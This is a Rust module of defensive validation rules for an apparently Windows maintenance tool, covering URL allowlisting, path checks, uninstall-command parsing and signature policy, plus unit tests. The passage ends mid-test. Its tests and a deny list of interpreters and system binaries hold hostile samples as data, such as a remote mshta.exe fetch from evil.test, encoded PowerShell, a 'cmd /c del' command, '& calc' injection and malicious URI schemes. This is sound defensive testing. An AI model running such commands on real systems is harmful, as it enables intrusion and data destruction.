//! Pure, platform-independent safety rules. Nothing here touches the OS, so every rule is
//! unit-tested on any machine.
//!
//! * which URIs / URLs the app may open (allowlist),
//! * how an installer-written `UninstallString` is parsed and judged,
//! * which paths are plain local absolute paths (no UNC, no `..`, no alternate data streams),
//! * validation of names that are passed to Windows APIs (services, scheduled tasks).
//!
//! Registry values, WMI strings, event text and file names are all attacker-influenceable by any
//! program running as the same user, so they are treated as untrusted input everywhere.

#![forbid(unsafe_code)]
// Several rules are only used by the Windows build; the Linux preview skips them.
#![cfg_attr(not(windows), allow(dead_code))]

/// Longest URL, command line or name we accept before refusing it.
pub const MAX_URL: usize = 2048;
pub const MAX_ARGS: usize = 1024;
pub const MAX_NAME: usize = 256;

// ---------------------------------------------------------------------------------------------
// URLs and URIs
// ---------------------------------------------------------------------------------------------

/// What `ShellExecute` may be asked to open. Everything else is refused.
#[derive(Debug, PartialEq, Eq, Clone, Copy)]
pub enum OpenKind {
    /// `http://` or `https://`: opens the default browser.
    Web,
    /// `ms-settings:...` or `windowsdefender:...`: Windows' own Settings / Security app.
    Settings,
}

fn has_bad_chars(s: &str) -> bool {
    s.chars().any(|c| c.is_control() || c.is_whitespace() || matches!(c, '"' | '<' | '>' | '^' | '|' | '`'))
}

/// Checks a URI before it is handed to `ShellExecuteW`: only `http`, `https`, `ms-settings` and
/// `windowsdefender` are allowed. No `file:`, no custom protocol handlers, no executable paths.
pub fn check_open_uri(uri: &str) -> Result<OpenKind, &'static str> {
    if uri.is_empty() || uri.len() > MAX_URL {
        return Err("empty or too long");
    }
    if has_bad_chars(uri) {
        return Err("contains spaces, quotes or control characters");
    }
    let lower = uri.to_ascii_lowercase();
    if lower.starts_with("https://") || lower.starts_with("http://") {
        let rest = &uri[lower.find("://").map_or(0, |i| i + 3)..];
        let authority = rest.split(['/', '?', '#']).next().unwrap_or("");
        // A user-info part is how look-alike URLs are written (https://bank.com@evil.test).
        if authority.contains('@') {
            return Err("addresses with a user name part are not opened");
        }
        if authority.is_empty() || authority.starts_with(['.', ':']) {
            return Err("missing host name");
        }
        return Ok(OpenKind::Web);
    }
    for scheme in ["ms-settings:", "windowsdefender:"] {
        if let Some(rest) = lower.strip_prefix(scheme) {
            // Only simple names and paths such as `windowsupdate-history` or `//network/`.
            if rest.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/' | ':')) && !rest.contains("..") {
                return Ok(OpenKind::Settings);
            }
            return Err("unexpected characters in the settings address");
        }
    }
    Err("only http, https and ms-settings addresses can be opened")
}

/// Turns what the user typed into a URL that is safe to hand to a browser as its only argument.
/// `example.com` becomes `https://example.com`. Only http and https are accepted; anything a
/// browser could read as a command-line switch (leading `-`), or that contains spaces, quotes or
/// control characters, is rejected.
pub fn normalize_user_url(url: &str) -> Result<Option<String>, &'static str> {
    let url = url.trim();
    if url.is_empty() {
        return Ok(None);
    }
    if url.starts_with('-') || url.starts_with('/') || url.starts_with('\\') {
        return Err("addresses cannot start with '-', '/' or '\\'");
    }
    if url.len() > MAX_URL {
        return Err("that address is too long");
    }
    if has_bad_chars(url) {
        return Err("addresses cannot contain spaces, quotes or control characters");
    }
    let lower = url.to_ascii_lowercase();
    let full = if lower.starts_with("http://") || lower.starts_with("https://") {
        url.to_owned()
    } else if url.contains("://") || has_scheme(&lower) {
        return Err("only http and https addresses are supported");
    } else {
        format!("https://{url}")
    };
    match check_open_uri(&full) {
        Ok(OpenKind::Web) => Ok(Some(full)),
        Ok(OpenKind::Settings) => Err("only http and https addresses are supported"),
        Err(e) => Err(e),
    }
}

/// `javascript:alert(1)`, `data:text/html,...`, `file:C:/x`: a scheme without `//`.
/// `host:8080` (letters then a colon then only digits) is a host with a port, not a scheme.
fn has_scheme(lower: &str) -> bool {
    let Some((scheme, rest)) = lower.split_once(':') else { return false };
    let is_scheme = !scheme.is_empty()
        && scheme.chars().next().is_some_and(|c| c.is_ascii_alphabetic())
        && scheme.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'));
    let port_like = !rest.is_empty() && rest.split('/').next().is_some_and(|p| p.chars().all(|c| c.is_ascii_digit()));
    is_scheme && !port_like
}

// ---------------------------------------------------------------------------------------------
// Local paths
// ---------------------------------------------------------------------------------------------

/// `C:\dir\file`: a drive letter plus a backslash. UNC (`\\server\share`), device
/// (`\\?\`, `\\.\`), drive-relative (`C:file`) and rooted-only (`\file`) paths are not "local
/// absolute" here, because opening them could reach the network or a device.
pub fn is_local_abs_path(p: &str) -> bool {
    let b = p.as_bytes();
    b.len() >= 3
        && b[0].is_ascii_alphabetic()
        && b[1] == b':'
        && (b[2] == b'\\' || b[2] == b'/')
        && !p.starts_with("\\\\")
        && !p.starts_with("//")
}

/// True when `p` has a `.` or `..` component (so a prefix test could be fooled), or any
/// character Windows does not allow in a path, or an alternate data stream (`file.exe:evil`).
pub fn has_path_tricks(p: &str) -> bool {
    if p.chars().any(|c| c.is_control() || matches!(c, '<' | '>' | '"' | '|' | '*' | '?')) {
        return true;
    }
    // The only ':' allowed is the one right after the drive letter.
    if p.char_indices().any(|(i, c)| c == ':' && i != 1) {
        return true;
    }
    p.split(['\\', '/']).any(|c| c == ".." || c == "." || c.ends_with(' ') || (c.ends_with('.') && c != ".." && c != "." && c.len() > 1))
}

/// A local, absolute, plain path that is safe to test and open.
pub fn is_plain_local_path(p: &str) -> bool {
    is_local_abs_path(p) && !has_path_tricks(p)
}

/// `path` is `root` or lies below it (case-insensitive, whole path components only).
/// Both must already be plain local paths; `..` tricks make this return false.
pub fn is_under(path: &str, root: &str) -> bool {
    if !is_plain_local_path(path) {
        return false;
    }
    let norm = |s: &str| s.replace('/', "\\").trim_end_matches('\\').to_ascii_lowercase();
    let (p, r) = (norm(path), norm(root));
    !r.is_empty() && (p == r || p.starts_with(&format!("{r}\\")))
}

/// File name (last component) of a Windows path.
pub fn file_name(p: &str) -> &str {
    p.rsplit(['\\', '/']).next().unwrap_or(p)
}

// ---------------------------------------------------------------------------------------------
// Names passed to Windows APIs
// ---------------------------------------------------------------------------------------------

/// A service short name as the Service Control Manager accepts it: no control characters
/// (a NUL would make the API see a shorter name than the one we checked against the protected
/// list), no path separators.
pub fn valid_service_name(n: &str) -> bool {
    !n.is_empty() && n.len() <= MAX_NAME && !n.chars().any(|c| c.is_control() || matches!(c, '\\' | '/'))
}

/// A scheduled task path such as `\Vendor\Task name`.
pub fn valid_task_path(p: &str) -> bool {
    p.starts_with('\\')
        && p.len() > 1
        && p.len() <= 512
        && !p.chars().any(|c| c.is_control() || matches!(c, '"' | '/' | '<' | '>' | '|' | '*' | '?'))
        && !p.split('\\').any(|c| c == "..")
}

/// Drive designator such as `C:` (used for `manage-bde`).
pub fn valid_drive(d: &str) -> bool {
    let b = d.as_bytes();
    b.len() == 2 && b[0].is_ascii_alphabetic() && b[1] == b':'
}

/// Bidirectional override / isolate / mark characters, used to disguise file names and text.
pub fn is_bidi_control(c: char) -> bool {
    matches!(c, '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}' | '\u{200E}' | '\u{200F}')
}

/// Characters that separate a program path from its arguments on a Windows command line.
///
/// Includes every Unicode whitespace, every control character, bidi marks, and zero-width /
/// ideographic spaces that are not always classified as whitespace (`U+200B`–`U+200D`, `U+FEFF`,
/// `U+3000`). Sanitisers must treat these as separators and **never delete** them during
/// normalisation — deleting a tab used to glue `prog.exe` to `--token=secret`.
pub fn is_command_separator(c: char) -> bool {
    c.is_whitespace() || c.is_control() || is_bidi_control(c) || matches!(c, '\u{200B}' | '\u{200C}' | '\u{200D}' | '\u{FEFF}' | '\u{3000}')
}

/// Display-safe copy of text from outside the app. Separators (controls, Unicode whitespace,
/// bidi marks) become an ASCII space so argument boundaries survive; length is limited.
pub fn clip_text(s: &str, max_chars: usize) -> String {
    s.chars().map(|c| if is_command_separator(c) { ' ' } else { c }).take(max_chars).collect()
}

/// Cuts a Windows string at its first NUL (the way every Win32 API reads it). Remaining separator
/// characters become ASCII spaces so command-line argument boundaries are preserved.
pub fn clean_registry_text(s: &str) -> String {
    let s = s.split('\0').next().unwrap_or("");
    s.chars().map(|c| if is_command_separator(c) { ' ' } else { c }).collect()
}

// ---------------------------------------------------------------------------------------------
// Uninstall strings
// ---------------------------------------------------------------------------------------------

/// How much the app trusts the program an uninstall string points at.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Trust {
    /// Under Program Files or Windows.
    Trusted,
    /// Anywhere else (for example a per-user install): allowed, but the user is warned.
    Untrusted,
}

/// A validated, ready-to-run uninstall command. `command_line` is exactly what will be started.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct UninstallPlan {
    pub exe: String,
    pub args: String,
    pub trust: Trust,
    pub warnings: Vec<String>,
    /// Authenticode status of `exe` when the plan was shown. The launch re-checks it on a locked
    /// handle and refuses if it differs.
    pub signature: FileSig,
}

impl UninstallPlan {
    /// The command exactly as it will run, for the confirmation dialog.
    pub fn command_line(&self) -> String {
        if self.args.is_empty() {
            format!("\"{}\"", self.exe)
        } else {
            format!("\"{}\" {}", self.exe, self.args)
        }
    }
}

/// Programs that are never accepted as "an uninstaller": command interpreters, script hosts and
/// living-off-the-land binaries. A registry value that points at one of these is not a real
/// uninstaller, whatever the display name says.
const DENIED_PROGRAMS: &[&str] = &[
    "cmd",
    "powershell",
    "powershell_ise",
    "pwsh",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "regsvr32",
    "regsvcs",
    "regasm",
    "msbuild",
    "installutil",
    "certutil",
    "bitsadmin",
    "wmic",
    "forfiles",
    "pcalua",
    "schtasks",
    "at",
    "sc",
    "reg",
    "regedit",
    "net",
    "net1",
    "taskkill",
    "bash",
    "wsl",
    "curl",
    "ftp",
    "tftp",
    "explorer",
    "conhost",
    "cmstp",
    "odbcconf",
    "msiexec",
    "control",
    "runas",
    "start",
    "ie4uinit",
    "syncappvpublishingserver",
];

fn denied_program(exe: &str) -> bool {
    let name = file_name(exe).to_ascii_lowercase();
    let stem = name.strip_suffix(".exe").unwrap_or(&name);
    DENIED_PROGRAMS.contains(&stem)
}

/// Expands `%NAME%` using only variables the caller says are trustworthy. Unknown names are
/// left as they are (and then fail the plain-path check).
pub fn expand_vars(s: &str, lookup: &dyn Fn(&str) -> Option<String>) -> String {
    let mut out = String::new();
    let mut rest = s;
    while let Some(i) = rest.find('%') {
        out.push_str(&rest[..i]);
        let after = &rest[i + 1..];
        match after.find('%') {
            Some(j) => {
                match lookup(&after[..j]) {
                    Some(v) => out.push_str(&v),
                    None => out.push_str(&rest[i..i + j + 2]),
                }
                rest = &after[j + 1..];
            }
            None => {
                out.push('%');
                rest = after;
            }
        }
    }
    out.push_str(rest);
    out
}

/// `{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}` (38 ASCII bytes).
pub fn is_guid(g: &str) -> bool {
    let b = g.as_bytes();
    b.len() == 38
        && b[0] == b'{'
        && b[37] == b'}'
        && b[1..37].iter().enumerate().all(|(i, c)| if [8, 13, 18, 23].contains(&i) { *c == b'-' } else { c.is_ascii_hexdigit() })
}

/// First product code `{GUID}` found in `cmd`, validated byte by byte (never slices through a
/// multi-byte character).
fn find_guid(cmd: &str) -> Option<&str> {
    let start = cmd.find('{')?;
    let g = cmd.get(start..start.checked_add(38)?)?;
    is_guid(g).then_some(g)
}

/// Splits the first token (a quoted path, or text up to the first `.exe`) from the rest.
fn split_program(cmd: &str) -> Result<(String, String), String> {
    if let Some(r) = cmd.strip_prefix('"') {
        let end = r.find('"').ok_or("unbalanced quotes in the uninstall command")?;
        return Ok((r[..end].to_owned(), r[end + 1..].trim().to_owned()));
    }
    let lower = cmd.to_ascii_lowercase();
    match lower.find(".exe") {
        Some(i) => Ok((cmd[..i + 4].to_owned(), cmd[i + 4..].trim().to_owned())),
        None => {
            // `msiexec /x {GUID}` has no ".exe"; take the first word.
            let word = cmd.split_whitespace().next().unwrap_or("");
            Ok((word.to_owned(), cmd[word.len()..].trim().to_owned()))
        }
    }
}

/// Judges and rebuilds an installer-written `UninstallString`. No shell is ever involved.
///
/// * MSI entries (`msiexec ... {GUID}`) are rebuilt as `<System32>\msiexec.exe /x {GUID}`; every
///   other option in the original text is dropped and the GUID is validated.
/// * Everything else must name a plain local absolute `.exe` (after expanding only trusted
///   variables), must not be a command interpreter, and must not carry control characters.
///   Programs outside `trusted_roots` get a warning.
///
/// `system_msiexec` is the absolute path of the real msiexec.exe.
pub fn plan_uninstall(
    raw: &str,
    trusted_roots: &[String],
    system_msiexec: &str,
    lookup: &dyn Fn(&str) -> Option<String>,
) -> Result<UninstallPlan, String> {
    let cmd = clean_registry_text(raw);
    let cmd = cmd.trim();
    if cmd.is_empty() {
        return Err("this program has no uninstall command".to_owned());
    }
    if cmd.len() > MAX_URL {
        return Err("the uninstall command is unreasonably long".to_owned());
    }
    let head = match cmd.strip_prefix('"') {
        Some(r) => r.split('"').next().unwrap_or(""),
        None => cmd.split_whitespace().next().unwrap_or(""),
    };
    if matches!(file_name(head).to_ascii_lowercase().as_str(), "msiexec" | "msiexec.exe") {
        let guid = find_guid(cmd).ok_or("the MSI uninstall command has no valid product code")?;
        return Ok(UninstallPlan {
            exe: system_msiexec.to_owned(),
            args: format!("/x {guid}"),
            trust: Trust::Trusted,
            warnings: Vec::new(),
            signature: FileSig::NotChecked,
        });
    }
    let (exe_raw, args) = split_program(cmd)?;
    let exe = expand_vars(&exe_raw, lookup);
    if !is_local_abs_path(&exe) {
        return Err(format!("the uninstaller must be a local absolute path, not \"{exe}\""));
    }
    if has_path_tricks(&exe) {
        return Err("the uninstaller path contains '..', stream or other special parts".to_owned());
    }
    if !exe.to_ascii_lowercase().ends_with(".exe") {
        return Err("the uninstaller is not an .exe".to_owned());
    }
    if denied_program(&exe) {
        return Err(format!("{} is a system tool, not a program uninstaller. Use Programs and Features instead.", file_name(&exe)));
    }
    if args.len() > MAX_ARGS {
        return Err("the uninstall arguments are unreasonably long".to_owned());
    }
    let trusted = trusted_roots.iter().any(|r| is_under(&exe, r));
    let mut warnings = Vec::new();
    if !trusted {
        warnings.push("This program is outside Program Files and Windows. Anyone who can write to your user registry could have changed this command. Only continue if you recognise the path.".to_owned());
    }
    if args.contains(['&', '|', '>', '<', '^']) {
        warnings.push("The arguments contain shell symbols. They are passed to the program as plain text; no shell runs them.".to_owned());
    }
    Ok(UninstallPlan {
        exe,
        args,
        trust: if trusted { Trust::Trusted } else { Trust::Untrusted },
        warnings,
        signature: FileSig::NotChecked,
    })
}

/// Authenticode status of a file as WinVerifyTrust reports it (no network: cached revocation data
/// only).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum FileSig {
    /// Not looked at yet (or a preview build).
    #[default]
    NotChecked,
    /// Valid signature embedded in the file.
    Signed,
    /// No embedded signature, but the file's hash is in a signed Windows catalog (most files that
    /// ship with Windows, such as msiexec.exe).
    SignedCatalog,
    /// No signature at all.
    Unsigned,
    /// A signature that does not verify: the file was changed after signing, or the certificate is
    /// distrusted or revoked.
    Invalid,
    /// Windows could not decide (for example, no trust provider).
    Unknown,
}

impl FileSig {
    pub fn label(self) -> &'static str {
        match self {
            FileSig::NotChecked => "not checked",
            FileSig::Signed => "valid digital signature",
            FileSig::SignedCatalog => "signed by a Windows catalog",
            FileSig::Unsigned => "no digital signature",
            FileSig::Invalid => "INVALID digital signature",
            FileSig::Unknown => "signature could not be checked",
        }
    }
}

/// What the signature means for an uninstall: `Err` refuses it, `Ok(Some(w))` adds a warning to
/// the confirmation dialog.
pub fn signature_policy(sig: FileSig) -> Result<Option<String>, String> {
    match sig {
        FileSig::Invalid => Err(
            "the uninstaller's digital signature is invalid (the file was changed after it was signed, or the certificate is not trusted)"
                .to_owned(),
        ),
        FileSig::Unsigned => Ok(Some("The uninstaller has no digital signature, so Windows cannot tell who made it.".to_owned())),
        FileSig::Unknown => Ok(Some("Windows could not check the uninstaller's digital signature.".to_owned())),
        FileSig::NotChecked | FileSig::Signed | FileSig::SignedCatalog => Ok(None),
    }
}

/// Maps a `WinVerifyTrust` result to a [`FileSig`]. Anything that is not success, "no signature" or
/// "cannot check this kind of file" counts as invalid (fail closed).
pub fn classify_wintrust(code: u32) -> FileSig {
    match code {
        0 => FileSig::Signed,
        0x800B_0100 => FileSig::Unsigned, // TRUST_E_NOSIGNATURE
        // TRUST_E_PROVIDER_UNKNOWN, TRUST_E_ACTION_UNKNOWN, TRUST_E_SUBJECT_FORM_UNKNOWN, CRYPT_E_FILE_ERROR
        0x800B_0001 | 0x800B_0002 | 0x800B_0003 | 0x8009_2003 => FileSig::Unknown,
        // Includes TRUST_E_BAD_DIGEST (0x80096010, file modified after signing), CERT_E_REVOKED,
        // CERT_E_UNTRUSTEDROOT, TRUST_E_EXPLICIT_DISTRUST, CERT_E_EXPIRED without a timestamp, ...
        _ => FileSig::Invalid,
    }
}

/// The final check before an uninstaller starts: the signature read from the locked file must be
/// the one the user saw, and must not be invalid.
pub fn launch_signature_check(shown: FileSig, now: FileSig) -> Result<(), String> {
    signature_policy(now)?;
    if now != shown {
        return Err(format!("the uninstaller's signature changed from \"{}\" to \"{}\" after it was shown", shown.label(), now.label()));
    }
    Ok(())
}

/// Turns what `GetFinalPathNameByHandleW(VOLUME_NAME_DOS)` returns (`\\?\C:\dir\file.exe`)
/// into a plain path. Network (`\\?\UNC\...`) and device paths give `None`.
pub fn final_path_to_plain(raw: &str) -> Option<String> {
    let p = raw.strip_prefix(r"\\?\").unwrap_or(raw);
    if p.get(..4).is_some_and(|h| h.eq_ignore_ascii_case(r"UNC\")) {
        return None;
    }
    is_plain_local_path(p).then(|| p.to_owned())
}

/// Same local path, ignoring case and `/` versus `\` (NTFS lookups are case-insensitive).
pub fn same_local_path(a: &str, b: &str) -> bool {
    let norm = |s: &str| s.trim().replace('/', "\\").trim_end_matches('\\').to_lowercase();
    norm(a) == norm(b)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn no_vars(_: &str) -> Option<String> {
        None
    }
    fn roots() -> Vec<String> {
        vec![r"C:\Program Files".to_owned(), r"C:\Program Files (x86)".to_owned(), r"C:\Windows".to_owned()]
    }
    const MSI: &str = r"C:\Windows\System32\msiexec.exe";

    // ---- Signatures and final paths (uninstall launch) ---------------------------------------

    #[test]
    fn wintrust_codes() {
        assert_eq!(classify_wintrust(0), FileSig::Signed);
        assert_eq!(classify_wintrust(0x800B_0100), FileSig::Unsigned);
        assert_eq!(classify_wintrust(0x8009_6010), FileSig::Invalid); // TRUST_E_BAD_DIGEST
        assert_eq!(classify_wintrust(0x800B_010C), FileSig::Invalid); // CERT_E_REVOKED
        assert_eq!(classify_wintrust(0x800B_0003), FileSig::Unknown);
        assert_eq!(classify_wintrust(0x8009_2003), FileSig::Unknown);
    }

    #[test]
    fn signature_policy_and_launch_check() {
        assert!(signature_policy(FileSig::Invalid).is_err());
        assert!(signature_policy(FileSig::Unsigned).unwrap().is_some());
        assert_eq!(signature_policy(FileSig::Signed), Ok(None));
        assert_eq!(signature_policy(FileSig::SignedCatalog), Ok(None));
        assert_eq!(launch_signature_check(FileSig::Signed, FileSig::Signed), Ok(()));
        assert_eq!(launch_signature_check(FileSig::Unsigned, FileSig::Unsigned), Ok(()));
        // Swapped for an unsigned file, or for a tampered one, after the dialog: refused.
        assert!(launch_signature_check(FileSig::Signed, FileSig::Unsigned).is_err());
        assert!(launch_signature_check(FileSig::Unsigned, FileSig::Signed).is_err());
        assert!(launch_signature_check(FileSig::Invalid, FileSig::Invalid).is_err());
        assert!(launch_signature_check(FileSig::SignedCatalog, FileSig::Signed).is_err());
    }

    #[test]
    fn final_paths() {
        assert_eq!(final_path_to_plain(r"\\?\C:\Program Files\App\u.exe").as_deref(), Some(r"C:\Program Files\App\u.exe"));
        assert_eq!(final_path_to_plain(r"C:\x\u.exe").as_deref(), Some(r"C:\x\u.exe"));
        assert_eq!(final_path_to_plain(r"\\?\UNC\server\share\u.exe"), None);
        assert_eq!(final_path_to_plain(r"\\?\unc\server\share\u.exe"), None);
        assert_eq!(final_path_to_plain(r"\\?\Volume{00000000-0000-0000-0000-000000000000}\u.exe"), None);
        assert_eq!(final_path_to_plain(r"\\?\C:\x\..\u.exe"), None);
        assert_eq!(final_path_to_plain("\\\\?\\é"), None);
        assert!(same_local_path(r"C:\Program Files\App\U.EXE", r"c:/program files/app/u.exe"));
        assert!(!same_local_path(r"C:\Program Files\App\u.exe", r"C:\Program Files\App2\u.exe"));
    }

    #[test]
    fn plans_start_unchecked() {
        let p = plan_uninstall(r#""C:\Program Files\App\u.exe" /S"#, &roots(), MSI, &no_vars).unwrap();
        assert_eq!(p.signature, FileSig::NotChecked);
    }

    // ---- URL allowlist -------------------------------------------------------------------

    #[test]
    fn open_uri_allowlist() {
        assert_eq!(check_open_uri("https://example.com/page"), Ok(OpenKind::Web));
        assert_eq!(check_open_uri("HTTP://example.com:8080/a?b=c#d"), Ok(OpenKind::Web));
        assert_eq!(check_open_uri("ms-settings:windowsupdate-history"), Ok(OpenKind::Settings));
        assert_eq!(check_open_uri("windowsdefender://network/"), Ok(OpenKind::Settings));
        for bad in [
            "file:///C:/Windows/System32/calc.exe",
            "file://evil/share/x.exe",
            "javascript:alert(1)",
            "data:text/html,<script>",
            "ms-msdt:/id PCWDiagnostic",
            "search-ms:query=x",
            "\\\\evil\\share\\x.exe",
            "C:\\Windows\\System32\\cmd.exe",
            "calc.exe",
            "https://",
            "https:///path",
            "https://bank.com@evil.test/",
            "https://a b",
            "https://a\"b",
            "https://a\r\nb",
            "ms-settings:..\\x",
            "ms-settings:x y",
            "",
        ] {
            assert!(check_open_uri(bad).is_err(), "should be refused: {bad:?}");
        }
        assert!(check_open_uri(&format!("https://a.test/{}", "x".repeat(MAX_URL))).is_err());
    }

    #[test]
    fn user_url_normalised() {
        assert_eq!(normalize_user_url("example.com"), Ok(Some("https://example.com".to_owned())));
        assert_eq!(normalize_user_url(" https://a.b/c?d=1 "), Ok(Some("https://a.b/c?d=1".to_owned())));
        assert_eq!(normalize_user_url("localhost:8080/x"), Ok(Some("https://localhost:8080/x".to_owned())));
        assert_eq!(normalize_user_url(""), Ok(None));
        for bad in [
            "--gpu-launcher=calc",
            "-x",
            "/c calc",
            "\\\\server\\share",
            "a b",
            "javascript:alert(1)",
            "data:text/html,x",
            "vbscript:x",
            "file:///C:/x",
            "file:C:/x",
            "about:blank",
            "ms-cxh://x",
            "ms-settings:network",
            "ftp://x.test",
            "https://a\"b",
        ] {
            assert!(normalize_user_url(bad).is_err(), "should be refused: {bad:?}");
        }
    }

    // ---- paths ---------------------------------------------------------------------------

    #[test]
    fn path_rules() {
        assert!(is_plain_local_path(r"C:\Program Files\App\unins000.exe"));
        assert!(is_plain_local_path("c:/Program Files/App/x.exe"));
        for bad in [
            r"\\server\share\x.exe",
            r"\\?\C:\x.exe",
            r"\\.\pipe\x",
            r"//server/share/x.exe",
            r"C:x.exe",
            r"\x.exe",
            r"x.exe",
            r"C:\Windows\..\Users\x\evil.exe",
            r"C:\Windows\.\x.exe",
            r"C:\a\b.exe:stream",
            "C:\\a\\b\u{0}.exe",
            "C:\\a\\b\n.exe",
            r"C:\a\b?.exe",
            r"C:\a \b.exe",
        ] {
            assert!(!is_plain_local_path(bad), "should not be plain: {bad:?}");
        }
    }

    #[test]
    fn under_root_uses_whole_components() {
        let r = r"C:\Windows";
        assert!(is_under(r"C:\Windows\System32\x.exe", r));
        assert!(is_under(r"c:\WINDOWS\x.exe", r));
        assert!(is_under(r"C:\Windows", r));
        assert!(!is_under(r"C:\WindowsEvil\x.exe", r), "prefix of a different folder name");
        assert!(!is_under(r"C:\Windows\..\Users\x\evil.exe", r), "dot-dot escape");
        assert!(!is_under(r"\\server\C:\Windows\x.exe", r));
        assert!(!is_under(r"C:\Users\x.exe", r));
        assert!(!is_under(r"C:\Windows\x.exe", ""));
    }

    // ---- names ---------------------------------------------------------------------------

    #[test]
    fn clip_text_maps_separators_to_spaces_never_deletes() {
        // Controls / tabs / CR / LF become spaces — never glue neighbouring tokens.
        assert_eq!(clip_text("a\u{0}b\r\nc\td", 100), "a b  c d");
        assert_eq!(clip_text("exe\u{202E}gpj.txt", 100), "exe gpj.txt");
        assert_eq!(clip_text("prog.exe\t--token=X", 100), "prog.exe --token=X");
        assert_eq!(clip_text("prog.exe\u{00A0}--token=X", 100), "prog.exe --token=X");
        assert_eq!(clip_text("prog.exe\u{200B}--token=X", 100), "prog.exe --token=X");
        assert_eq!(clip_text(&"x".repeat(5000), 10).len(), 10);
        assert_eq!(clip_text("héllo", 3), "hél");
    }

    #[test]
    fn clean_registry_text_preserves_argument_boundaries() {
        assert_eq!(clean_registry_text("C:\\Tools\\a.exe\t--secret=Y\0junk"), r"C:\Tools\a.exe --secret=Y");
        assert_eq!(clean_registry_text("a\rb\nc"), "a b c");
        assert_eq!(clean_registry_text("a\r\nb"), "a  b");
    }

    #[test]
    fn name_validation() {
        assert!(valid_service_name("Spooler"));
        assert!(!valid_service_name("wuauserv\0x"));
        assert!(!valid_service_name(""));
        assert!(!valid_service_name(r"a\b"));
        assert!(valid_task_path(r"\Vendor\My Task"));
        assert!(!valid_task_path("NoLeadingSlash"));
        assert!(!valid_task_path("\\a\"b"));
        assert!(!valid_task_path("\\a\\..\\b"));
        assert!(!valid_task_path("\\"));
        assert!(valid_drive("C:"));
        assert!(!valid_drive("-?"));
        assert!(!valid_drive("C:\\"));
        assert_eq!(clean_registry_text("good\0evil"), "good");
        // CR and LF are each mapped to a space (never deleted).
        assert_eq!(clean_registry_text("a\r\nb"), "a  b");
    }

    // ---- uninstall strings -------------------------------------------------------------

    #[test]
    fn msi_is_rebuilt_from_the_guid_only() {
        let g = "{12345678-1234-1234-1234-1234567890AB}";
        let p = plan_uninstall(&format!("MsiExec.exe /I{g}"), &roots(), MSI, &no_vars).unwrap();
        assert_eq!(p.exe, MSI);
        assert_eq!(p.args, format!("/x {g}"));
        assert_eq!(p.trust, Trust::Trusted);
        // Extra options and quiet flags in the original are dropped.
        let p = plan_uninstall(&format!("msiexec /x {g} /qn REBOOT=ReallySuppress & calc"), &roots(), MSI, &no_vars).unwrap();
        assert_eq!(p.args, format!("/x {g}"));
        assert_eq!(p.command_line(), format!("\"{MSI}\" /x {g}"));
        assert!(plan_uninstall("MsiExec.exe /X{bad}", &roots(), MSI, &no_vars).is_err());
        assert!(plan_uninstall("msiexec /x", &roots(), MSI, &no_vars).is_err());
        assert!(plan_uninstall("msiexec /x {12345678-1234-1234-1234-1234567890AG}", &roots(), MSI, &no_vars).is_err());
    }

    #[test]
    fn msi_guid_with_multibyte_text_does_not_panic() {
        // Used to slice through a UTF-8 character.
        for s in [
            "msiexec /x {é2345678-1234-1234-1234-1234567890AB}",
            "msiexec /x {1234567é-1234-1234-1234-1234567890A\u{10348}",
            "msiexec {€€€€€€€€€€€€€€€€€€€€€€€€€€€€€€€€€€€€€}",
            "msiexec /x {",
        ] {
            assert!(plan_uninstall(s, &roots(), MSI, &no_vars).is_err(), "{s:?}");
        }
    }

    #[test]
    fn exe_uninstallers() {
        let p = plan_uninstall(r#""C:\Program Files\App\unins000.exe" /SILENT"#, &roots(), MSI, &no_vars).unwrap();
        assert_eq!(p.exe, r"C:\Program Files\App\unins000.exe");
        assert_eq!(p.args, "/SILENT");
        assert_eq!(p.trust, Trust::Trusted);
        assert!(p.warnings.is_empty());
        // Unquoted, with a space in the path: the text up to ".exe" is the program.
        let p = plan_uninstall(r"C:\Program Files\App\uninstall.exe /S", &roots(), MSI, &no_vars).unwrap();
        assert_eq!(p.args, "/S");
        // Outside Program Files / Windows: allowed but flagged.
        let p = plan_uninstall(r#""C:\Users\bob\AppData\Local\App\unins.exe""#, &roots(), MSI, &no_vars).unwrap();
        assert_eq!(p.trust, Trust::Untrusted);
        assert!(!p.warnings.is_empty());
        // Trusted variables are expanded; unknown ones are not.
        let look = |n: &str| (n.eq_ignore_ascii_case("ProgramFiles")).then(|| r"C:\Program Files".to_owned());
        let p = plan_uninstall(r#""%ProgramFiles%\App\u.exe" /x"#, &roots(), MSI, &look).unwrap();
        assert_eq!(p.exe, r"C:\Program Files\App\u.exe");
        assert!(plan_uninstall(r#""%EvilDir%\u.exe""#, &roots(), MSI, &look).is_err());
        assert!(!plan_uninstall(r#""C:\Program Files\App\u.exe" a & b"#, &roots(), MSI, &no_vars).unwrap().warnings.is_empty());
    }

    #[test]
    fn dangerous_uninstall_strings_are_refused() {
        for bad in [
            "cmd /c del C:\\x",
            r"C:\Windows\System32\cmd.exe /c calc",
            r#""C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -enc AAAA"#,
            r"C:\Windows\System32\rundll32.exe shell32.dll,Control_RunDLL",
            r"C:\Windows\System32\mshta.exe http://evil.test/x.hta",
            r#""\\evil\share\u.exe""#,
            r"\\evil\share\u.exe /S",
            r"C:\Program Files\..\Users\x\evil.exe",
            r#""C:\Program Files\App\u.exe:evil.exe""#,
            r"C:\Program Files\App\setup.bat",
            r"C:\Program Files\App\u.cmd /x",
            r"u.exe /S",
            r#""C:\Program Files\App\u.exe"#,
            "",
            "   ",
        ] {
            assert!(plan_uninstall(bad, &roots(), MSI, &no_vars).is_err(), "should be refused: {bad:?}");
        }
        // NUL cuts the string; other separators become spaces (never glue `/S` onto `calc`).
        let p = plan_uninstall("\"C:\\Program Files\\A\\u.exe\" /S\0 & calc", &roots(), MSI, &no_vars).unwrap();
        assert_eq!(p.args, "/S");
        let p = plan_uninstall("\"C:\\Program Files\\A\\u.exe\" /S\r\ncalc", &roots(), MSI, &no_vars).unwrap();
        assert_eq!(p.args, "/S  calc");
        // Absurd lengths.
